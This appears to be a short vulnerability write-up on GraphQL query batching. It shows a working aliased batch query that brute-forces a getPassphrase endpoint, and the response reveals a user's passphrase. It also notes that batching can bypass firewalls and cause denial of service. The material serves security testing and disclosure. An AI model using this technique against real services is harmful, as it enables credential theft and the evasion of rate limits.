## Details

GraphQL supports batched queries. This feature can be abused to bypass web application firewalls and conduct denial of service attacks.

### Technical Details

The `getPassphrase` endpoint can be brute forced to find passphrases of all users.

```
query Query {
  first: 	getPassphrase(reminder:"t"){
passphrase,
reminder
  
}
  second: getPassphrase(reminder:"te"){
passphrase,
reminder

}
  third: getPassphrase(reminder:"test"){
passphrase,
reminder
  
}
}
```

Result:

```
{
  "data": {
    "first": null,
    "second": null,
    "third": {
      "passphrase": "397a363a383a3180496e6d3371714a7c",
      "reminder": "test"
    }
  }
}
```

### References


* https://lab.wallarm.com/graphql-batching-attack/
* https://blog.assetnote.io/2021/08/29/exploiting-graphql/
* https://www.whiteoaksecurity.com/blog/graphql-batching-attacks-turbo-intruder/
